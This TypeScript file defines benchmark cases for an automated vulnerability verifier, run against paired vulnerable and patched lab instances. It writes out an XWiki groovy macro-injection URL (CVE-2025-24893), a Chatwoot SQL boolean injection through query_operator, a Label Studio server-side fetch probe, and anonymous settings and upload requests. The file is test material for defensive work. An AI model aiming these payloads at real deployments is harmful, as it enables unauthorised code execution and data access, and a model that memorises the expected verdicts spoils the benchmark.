/**
 * Oracle Upper-Bound non-AuthZ / unauthenticated-access catalog (`$0` LLM verifier-ceiling specs).
 *
 * Split out of `upper-bound-cases.ts` (which stays under its 800-LOC cap) and registered by
 * `scripts/oracle-upper-bound.ts` behind `--suite non-authz|all` (the default remains the AuthZ catalog).
 *
 * Every route below is source-verified against the warm-farm trees (`<farmDir>/repos/<app>[-clean]`) and the public
 * upstream advisories:
 *
 * - XWiki 15.10.10 / 15.10.11: the `Main.SolrSearch` / `Main.SolrSearchMacros` RSS renderer evaluates guest-supplied
 *   macro text (CVE-2025-24893, SSTI); 15.10.11 is the clean twin that escapes it. The farm deploys XWiki at the
 *   ROOT web context (`/bin/get/Main/SolrSearch`, matching the seeder's `/rest/wikis/xwiki` health path; the old
 *   `/xwiki/bin/...` prefix 404s on both twins and left the injection baseline unhealthy). `media=rss` selects the
 *   feed renderer. The host mints the arithmetic challenge, so no probe string is carried by the spec.
 * - Chatwoot: `POST /api/v1/accounts/:accountId/contacts/filter` interpolates `query_operator` into the SQL
 *   predicate (CVE-2025-21628); the clean twin rejects any operator that is not exactly `AND`/`OR`
 *   (`validate_query_operator`, `filter_helper.rb`), so the same filter payload yields a hostile boolean only on the
 *   vulnerable instance. A host-minted `numeric` boolean pair is injected through that operator slot with a valid
 *   `AND 1=1` base, keeping the baseline a healthy 200. The filter route is authenticated, so EVERY arm runs as the
 *   seeded same-tenant agent (`rt.roles.peer ?? rt.roles.victim`): anonymous requests 401 on both the true and the
 *   false arm (settling as `baseline_error`), and the owner is a forbidden shortcut persona at `attacker_provenance`,
 *   so the lower-privilege peer is the attacker-eligible principal (owner only when no peer is seeded).
 * - Label Studio: the project import-from-URL path fetches a caller-supplied URL server-side (CVE-2023-47116); the
 *   clean twin routes the same import through the guarded `tasks_from_url` validation. The host mints the OOB
 *   carrier, so the spec never contains a callback host. The injection MUST be `application/x-www-form-urlencoded`
 *   (`url=<canaryUrl>`): 1.9.1 treats a JSON body as an inline task array, so only the form-encoded `url=` field
 *   reaches `tasks_from_url` and produces the server-side fetch. The import route is authenticated as well, so the
 *   canary arm carries the seeded same-tenant member (`rt.roles.peer ?? rt.roles.victim`): an anonymous import is
 *   refused before the server-side fetch and can never produce a callback, and the owner is a forbidden privileged
 *   persona for `prove.oob` (`oob_privileged_persona_forbidden`), so the owner is used only when no peer is seeded.
 * - The unauthenticated CWE-306 server-settings mutation (`app: directus`, the farm's Missing-Authentication model):
 *   `PATCH /settings` writes the administrator-only `directus_settings` singleton (`controllers/settings.ts`). The same
 *   Mode-D trace reads the settings, mutates one field, and reads it back; the anonymous caller is denied on both
 *   twins, so the clean twin is a `0` FP control and the trace still executes (never skipped) against a real,
 *   source-verified route.
 * - Documenso: `POST /api/files/upload-pdf` (`apps/remix/server/api/files/files.ts`) normalizes the multipart `file` and
 *   calls `putNormalizedPdfFileServerSide` with no session/ownership check on v2.11.0, creating a `DocumentData` row
 *   for an anonymous caller (CVE-2026-82472, CWE-306). v2.22.0 resolves an upload user first and answers
 *   `401 {"error":"Unauthorized"}` (plus CSRF `403` for a missing/foreign `Origin`), so the host-settled
 *   member-control-vs-anonymous-probe isolation trace (control `rt.roles.peer ?? rt.roles.victim`, after a plain
 *   credential-free `GET` records the namespace's `401` guard) confirms on 2.11.0 and stays a `0` FP control on 2.22.0.
 *
 * Turn scripts are deterministic, structural, credential-free, and driven only by host-settled `ctx.prove.*` calls
 * (Mode D), claim-free credential-free `ctx.http.get` guard probes, and runtime-resolved seeds. Bodies are plain benign data; the UNTOUCHED confirmation kernel decides every
 * verdict. `expectedConfirmed` is `true` for vulnerable variants and `false` for clean twins (`0` FP is the bar).
 */
import type { JsonRecord, SynthChainStep } from './synth-llm/types.ts'
import {
  seedValue,
  type FarmFields,
  type UpperBoundCaseSpec,
  type UpperBoundRuntime,
  type UpperBoundVariant,
} from './upper-bound-cases.ts'

/** Kernel custody families exercised by this catalog (plus the dedicated CWE-306 missing-auth model). */
export const NONAUTHZ_ORACLE_FAMILIES: ReadonlySet<string> = new Set([
  'compute_expr',
  'query_differential',
  'oob_custody',
  'missing_authentication',
])

/** `verify_finding` oracle ids pinned by the non-AuthZ Mode-D traces. */
export const NONAUTHZ_ORACLE_IDS: ReadonlySet<string> = new Set(['ssti', 'sqli_boolean', 'ssrf'])

/**
 * One Mode-D trace step: a host-settled `ctx.prove.<method>(args)` claim, or a plain brokered credential-free
 * `ctx.http.get(route)` (no persona => the host records an `anonymous` exchange and registers NO proof claim). The
 * plain GET is how a trace records a namespace auth guard (its `401`) without emitting a failing boundary claim.
 */
export type NonauthzTraceCall =
  | readonly [method: string, args: JsonRecord]
  | { readonly credentialFreeGet: string }

const traceLine = (call: NonauthzTraceCall): string =>
  'credentialFreeGet' in call
    ? `  await ctx.http.get(${JSON.stringify(call.credentialFreeGet)})`
    : `  await ctx.prove.${call[0]}(${JSON.stringify(call[1])})`

/**
 * A host-settled Mode-D trace: every arm is executed by the host (`ctx.prove.*`); the script itself never reports a
 * verdict. `oracle` pins the non-AuthZ `verify_finding` routing when the proof family needs it; the unauthenticated
 * mutation trace settles through the universal `ctx.prove.mutation` host executor instead.
 */
export function nonauthzProveScript(
  calls: ReadonlyArray<NonauthzTraceCall>,
  title: string,
  oracle?: string,
): SynthChainStep {
  const script = [
    `// kovo upper-bound Mode-D non-AuthZ trace: ${title}`,
    'export default async function verify(ctx) {',
    ...calls.map(traceLine),
    `  return ctx.summary({ title: ${JSON.stringify(title)} })`,
    '}',
    '',
  ].join('\n')
  return { tool: 'verify_finding', args: { script, title, ...(oracle ? { oracle } : {}) } }
}

/** Same spec on the vulnerable instance and on its clean twin (`state/<app>-clean`). */
function nonauthzTwinPair(id: string, fields: FarmFields): UpperBoundCaseSpec[] {
  const variant = (v: UpperBoundVariant): UpperBoundCaseSpec => ({
    ...fields,
    id: `${id}-${v}`,
    variant: v,
    target: 'farm',
    expectedConfirmed: v === 'vuln',
  })
  return [variant('vuln'), variant('clean')]
}

/** Clean-only `0` FP control: the pinned upstream build enforces the boundary, so there is no vuln twin to confirm. */
function nonauthzCleanControl(id: string, fields: FarmFields): UpperBoundCaseSpec {
  return { ...fields, id, variant: 'clean', target: 'farm', expectedConfirmed: false }
}

const JSON_HEADERS = Object.freeze({ 'content-type': 'application/json' })

// ---------------------------------------------------------------------------------------------
// XWiki 15.10.10 / 15.10.11 — guest SolrSearch macro SSTI (CVE-2025-24893; compute_expr / ssti)
// ---------------------------------------------------------------------------------------------

const XWIKI_SOLR_SEARCH = '/bin/get/Main/SolrSearch'
const XWIKI_SOLR_MACROS = '/bin/view/Main/SolrSearchMacros'

/**
 * The RSS renderer evaluates `text` after the surrounding async/groovy macro context; the host substitutes only the
 * arithmetic challenge (`{{expr}}` -> `operandA*operandB`), so this spec never carries a probe expression. The wiki
 * macro frame is percent-encoded exactly as in the upstream PoC (`%7B`/`%7D`), while `{{expr}}` stays literal for the
 * host substitution pass.
 */
const XWIKI_GROOVY_OPEN = '%7B%7Basync%20async%3Dfalse%7D%7D%7B%7Bgroovy%7D%7D'
const XWIKI_GROOVY_CLOSE = '%7B%7B%2Fgroovy%7D%7D%7B%7B%2Fasync%7D%7D'

function xwikiSolrText(challenge: string): string {
  return `${XWIKI_SOLR_SEARCH}?media=rss&text=%7D%7D%7D${XWIKI_GROOVY_OPEN}println(${challenge})${XWIKI_GROOVY_CLOSE}`
}

const XWIKI_SOLR_SSTI: FarmFields = {
  app: 'xwiki',
  oracleFamily: 'compute_expr',
  protocol: 'rest',
  mode: 'D',
  summary:
    'Guest SolrSearch RSS renderer evaluates a host-minted arithmetic challenge (CVE-2025-24893 SSTI)',
  endpoints: [
    ['GET', XWIKI_SOLR_SEARCH],
    ['GET', XWIKI_SOLR_MACROS],
  ],
  turns: () => [
    nonauthzProveScript(
      [
        [
          'injection',
          {
            method: 'GET',
            control: xwikiSolrText('%22kovo-benign-control%22'),
            probe: xwikiSolrText('{{expr}}'),
            expressionFamily: 'ssti',
            vulnClass: 'ssti',
          },
        ],
      ],
      'Guest SolrSearch macro evaluates a host-minted arithmetic challenge',
      'ssti',
    ),
  ],
}

// ---------------------------------------------------------------------------------------------
// Chatwoot — contacts filter SQL injection (CVE-2025-21628; query_differential / sqli_boolean)
// ---------------------------------------------------------------------------------------------

const CONTACTS_FILTER = '/api/v1/accounts/:accountId/contacts/filter'

/** A non-empty, always-true base operator so the baseline predicate stays valid SQL (and a healthy 200). */
const CHATWOOT_QUERY_OPERATOR_BASE = 'AND 1=1'
/** Seed value for the (parameterized) `is_greater_than` value slot; never part of the injection. */
const CHATWOOT_FILTER_VALUE = '2024-01-01'

function chatwootFilterPayload(queryOperator: string): JsonRecord {
  return {
    payload: [
      {
        attribute_key: 'last_activity_at',
        filter_operator: 'is_greater_than',
        values: [CHATWOOT_FILTER_VALUE],
        // The vulnerable instance interpolates this operator verbatim into the SQL predicate; 3.16.0 rejects
        // anything that is not exactly AND/OR. The host-minted boolean pair lands only in this slot.
        query_operator: queryOperator,
      },
    ],
  }
}

/**
 * One boolean-differential arm on the contacts filter (same route + persona, only the query operator differs).
 * The route is authenticated, so every arm presents the seeded owner persona; an anonymous arm would 401 on both
 * predicates and never reach the interpolated `query_operator`.
 */
function chatwootFilterArm(path: string, queryOperator: string, persona: string): JsonRecord {
  return {
    target: path,
    options: {
      method: 'POST',
      persona,
      headers: JSON_HEADERS,
      body: JSON.stringify(chatwootFilterPayload(queryOperator)),
    },
  }
}

const CHATWOOT_CONTACTS_FILTER_SQLI: FarmFields = {
  app: 'chatwoot',
  oracleFamily: 'query_differential',
  protocol: 'rest',
  mode: 'D',
  summary:
    'Contacts filter interpolates a host-minted boolean operator into its SQL predicate (CVE-2025-21628)',
  endpoints: [
    ['POST', CONTACTS_FILTER],
    ['GET', '/api/v1/accounts/:accountId/contacts'],
  ],
  turns: (rt: UpperBoundRuntime) => {
    const account = seedValue(
      rt,
      'private_seed_object.account_id',
      seedValue(rt, 'org_a_owner.account_id', '1'),
    )
    const path = `/api/v1/accounts/${account}/contacts/filter`
    // Authenticated same-tenant agent arms: the filter route 401s anonymous requests on both predicates, so the only
    // difference between control and variant stays the host-minted operator in the JSON body. The lower-privilege
    // peer (`org_a_member`) is attacker-eligible; the owner (`rt.roles.victim`) is a forbidden shortcut persona at
    // `attacker_provenance` and is only the fallback when the target seeds no peer.
    const persona = rt.roles.peer ?? rt.roles.victim
    return [
      nonauthzProveScript(
        [
          [
            'booleanDiff',
            {
              baseline: chatwootFilterArm(path, '{{boolBase}}', persona),
              control: chatwootFilterArm(path, '{{boolTrue}}', persona),
              variant: chatwootFilterArm(path, '{{boolFalse}}', persona),
              booleanBase: CHATWOOT_QUERY_OPERATOR_BASE,
              booleanStyle: 'numeric',
              vulnClass: 'sqli_boolean',
            },
          ],
        ],
        'Contacts filter differs between host-minted true and false predicates',
        'sqli_boolean',
      ),
    ]
  },
}

// ---------------------------------------------------------------------------------------------
// Label Studio — import-from-URL SSRF (CVE-2023-47116; oob_custody / ssrf)
// ---------------------------------------------------------------------------------------------

const LABEL_STUDIO_IMPORT = '/api/projects/:projectId/import'

/**
 * Label Studio 1.9.1 `POST /api/projects/<id>/import` only reaches `tasks_from_url` (the server-side fetch,
 * `data_import.py`) for a form-encoded `url=` field. A JSON body is parsed as an inline task array (or rejected as a
 * malformed import payload), so the SSRF primitive never fires; the host-minted canary URL therefore has to travel as
 * the raw `url=<canaryUrl>` form value. The placeholder stays literal (`url={{canaryUrl}}`) because the prove.oob host
 * executor substitutes the minted URL by plain string replace before sending — URL-encoding the placeholder would hide
 * it from that substitution pass. Colons/slashes are valid unescaped in `application/x-www-form-urlencoded` values, so
 * the rendered body parses back to the exact canary URL on both twins.
 */
const FORM_HEADERS = Object.freeze({ 'content-type': 'application/x-www-form-urlencoded' })

const LABEL_STUDIO_SSRF_OOB: FarmFields = {
  app: 'label-studio',
  oracleFamily: 'oob_custody',
  protocol: 'rest',
  mode: 'D',
  summary:
    'Project import-from-URL fetches a host-minted OOB carrier server-side (CVE-2023-47116 SSRF)',
  endpoints: [
    ['POST', LABEL_STUDIO_IMPORT],
    ['POST', '/api/webhooks'],
    ['POST', '/api/tasks/:taskId/annotations'],
  ],
  turns: (rt: UpperBoundRuntime) => {
    const project = seedValue(rt, 'private_seed_object.id', '1')
    // The import route is authenticated (an anonymous import is refused before `tasks_from_url`), and the owner is a
    // forbidden privileged persona for `prove.oob`, so the canary arm rides the seeded lower-privilege peer
    // (`org_a_member`), falling back to the owner only when no peer is seeded.
    const persona = rt.roles.peer ?? rt.roles.victim
    return [
      nonauthzProveScript(
        [
          [
            'oob',
            {
              inject: {
                target: `/api/projects/${project}/import`,
                method: 'POST',
                headers: FORM_HEADERS,
                body: 'url={{canaryUrl}}',
                persona,
              },
              vulnClass: 'ssrf',
            },
          ],
        ],
        'Import-from-URL performs a server-side fetch of the host-minted canary',
        'ssrf',
      ),
    ]
  },
}

// ---------------------------------------------------------------------------------------------
// Unauthenticated server-settings mutation (CWE-306; missing_authentication)
// ---------------------------------------------------------------------------------------------

const UNAUTH_ADMIN_SETTINGS = '/settings'

const UNAUTH_ADMIN_MUTATION: FarmFields = {
  app: 'directus',
  oracleFamily: 'missing_authentication',
  protocol: 'rest',
  mode: 'D',
  summary:
    'Anonymous PATCH flips the server-owned settings singleton through the administrator-only settings surface (CWE-306)',
  endpoints: [
    ['GET', UNAUTH_ADMIN_SETTINGS],
    ['PATCH', UNAUTH_ADMIN_SETTINGS],
  ],
  turns: () => [
    nonauthzProveScript(
      [
        [
          'mutation',
          {
            readRoute: UNAUTH_ADMIN_SETTINGS,
            readMethod: 'GET',
            mutation: {
              method: 'PATCH',
              path: UNAUTH_ADMIN_SETTINGS,
              headers: JSON_HEADERS,
              body: JSON.stringify({ default_language: 'en-US' }),
            },
            // `GET /settings` is the `{ data: <directus_settings singleton> }` envelope (`controllers/settings.ts`).
            fieldPath: 'data.default_language',
            impactClass: 'other',
          },
        ],
      ],
      'Anonymous caller persists a server-owned administrator-only setting',
    ),
  ],
}

// ---------------------------------------------------------------------------------------------
// Documenso v2.11.0 / v2.22.0 — unauthenticated PDF upload (CVE-2026-82472; missing_authentication)
// ---------------------------------------------------------------------------------------------

const DOCUMENSO_UPLOAD_PDF = '/api/files/upload-pdf'
/** Session-guarded `GET` sub-route of the same `/api/files` Hono router (`401` to a credential-free caller on both twins). */
const DOCUMENSO_ENVELOPE_ITEM = '/api/files/envelope/env_1/envelopeItem/item_1'
const DOCUMENSO_UPLOAD_BOUNDARY = 'kovo-ub-cwe306-upload'

/**
 * Minimal valid one-page PDF (catalog / pages / page / content stream / Helvetica font, correct xref offsets). The
 * uploaded part is a real PDF on both twins, so the live differential is the authentication check, never a parser
 * error.
 */
function minimalPdf(): string {
  const stream = 'BT /F1 12 Tf 20 100 Td (kovo upper bound) Tj ET'
  const objects = [
    '<< /Type /Catalog /Pages 2 0 R >>',
    '<< /Type /Pages /Kids [3 0 R] /Count 1 >>',
    '<< /Type /Page /Parent 2 0 R /MediaBox [0 0 200 200] /Resources << /Font << /F1 5 0 R >> >> /Contents 4 0 R >>',
    `<< /Length ${stream.length} >>\nstream\n${stream}\nendstream`,
    '<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica >>',
  ]
  const parts = ['%PDF-1.4\n']
  const offsets: number[] = []
  let length = parts[0]!.length
  objects.forEach((body, i) => {
    offsets.push(length)
    const obj = `${i + 1} 0 obj\n${body}\nendobj\n`
    parts.push(obj)
    length += obj.length
  })
  const rows = [
    '0000000000 65535 f ',
    ...offsets.map(offset => `${String(offset).padStart(10, '0')} 00000 n `),
  ]
  parts.push(`xref\n0 ${rows.length}\n${rows.join('\n')}\n`)
  parts.push(`trailer\n<< /Size ${rows.length} /Root 1 0 R >>\nstartxref\n${length}\n%%EOF\n`)
  return parts.join('')
}

/** One `multipart/form-data` part named `file` (`ZUploadPdfRequestSchema`), no credential material. */
function uploadPdfMultipart(): string {
  return [
    `--${DOCUMENSO_UPLOAD_BOUNDARY}`,
    'Content-Disposition: form-data; name="file"; filename="kovo-ub.pdf"',
    'Content-Type: application/pdf',
    '',
    minimalPdf(),
    `--${DOCUMENSO_UPLOAD_BOUNDARY}--`,
    '',
  ].join('\r\n')
}

/** The upload route is a same-origin mutating call; `Origin` is `<origin:0>` (resolved by the host placeholder pass). */
const DOCUMENSO_UPLOAD_HEADERS = Object.freeze({
  'content-type': `multipart/form-data; boundary=${DOCUMENSO_UPLOAD_BOUNDARY}`,
  origin: '<origin:0>',
})

/**
 * CVE-2026-82472 (CWE-306), live-verified on the pinned twins (`v2.11.0` :13001 vs `v2.22.0` :13051): the multipart
 * upload creates a `DocumentData` row for a caller with no session/ownership (2.11.0 `200 { data, id, initialData,
 * type }`) while 2.22.0 resolves the upload user and answers `401 {"error":"Unauthorized"}`. The host-settled
 * `ctx.prove.isolation` trace runs the authenticated upload as the allowed control and the byte-identical anonymous
 * upload as the probe; the authenticated-vs-anonymous actor differential confirms the missing authentication on 2.11.0
 * and the clean twin's denied probe keeps it a `0` FP control. The control is the attacker-eligible same-tenant member
 * (`rt.roles.peer ?? rt.roles.victim`): the owner is a forbidden shortcut persona at `attacker_provenance`. Both `POST`
 * routes of the 2.11.0 `/api/files` router skip authentication, so a plain credential-free `GET` on the
 * session-guarded envelope-item sub-route first records the `401` that proves the namespace is non-public; it is NOT a
 * `ctx.prove.*` claim (an isolation there would register a failing `probe_denied` boundary beside the real proof).
 */
const DOCUMENSO_UNAUTH_UPLOAD_PDF: FarmFields = {
  app: 'documenso',
  oracleFamily: 'missing_authentication',
  protocol: 'rest',
  mode: 'D',
  summary:
    'Anonymous caller creates a DocumentData row through the upload-pdf route (CVE-2026-82472, CWE-306)',
  endpoints: [
    ['GET', '/api/files/envelope/:envelopeId/envelopeItem/:envelopeItemId'],
    ['POST', DOCUMENSO_UPLOAD_PDF],
  ],
  turns: (rt: UpperBoundRuntime) => {
    const controlPersona = rt.roles.peer ?? rt.roles.victim
    return [
      nonauthzProveScript(
        [
          // Namespace auth guard: host-recorded anonymous 401 on the envelope-item sub-route (no proof claim).
          { credentialFreeGet: DOCUMENSO_ENVELOPE_ITEM },
          [
            'isolation',
            {
              route: DOCUMENSO_UPLOAD_PDF,
              method: 'POST',
              controlPersona,
              // No persona => a credential-free anonymous probe (the live unauthenticated arm).
              probePersona: null,
              // The member upload is a legitimate control; the actor differential (credentialed vs anonymous) is the boundary.
              expectControlDenied: false,
              controlOptions: { headers: DOCUMENSO_UPLOAD_HEADERS, body: uploadPdfMultipart() },
              probeOptions: { headers: DOCUMENSO_UPLOAD_HEADERS, body: uploadPdfMultipart() },
              vulnClass: 'missing_authentication',
              actorTenants: { [controlPersona]: 'org-a' },
              message: 'Anonymous upload accepted beside the authenticated member control',
            },
          ],
        ],
        'Anonymous caller persists a DocumentData row through the upload-pdf route',
      ),
    ]
  },
}

/**
 * Non-AuthZ / unauthenticated-access warm-farm cases: four paired vuln + clean-twin specs plus one clean-only control
 * (`expectedConfirmed: false` on every clean case, `0` FP). Selected by `--suite non-authz|all`.
 */
export const NONAUTHZ_UPPER_BOUND_CASES: readonly UpperBoundCaseSpec[] = Object.freeze([
  ...nonauthzTwinPair('xwiki-solr-ssti', XWIKI_SOLR_SSTI),
  ...nonauthzTwinPair('chatwoot-contacts-filter-sqli', CHATWOOT_CONTACTS_FILTER_SQLI),
  ...nonauthzTwinPair('label-studio-ssrf-oob', LABEL_STUDIO_SSRF_OOB),
  // Directus v10.4.0 enforces PATCH /settings (live CWE-306 is the documenso pair), so this stays a clean-only control.
  nonauthzCleanControl('unauth-admin-mutation-cwe306-clean', UNAUTH_ADMIN_MUTATION),
  ...nonauthzTwinPair('documenso-unauth-upload-pdf-cwe306', DOCUMENSO_UNAUTH_UPLOAD_PDF),
])
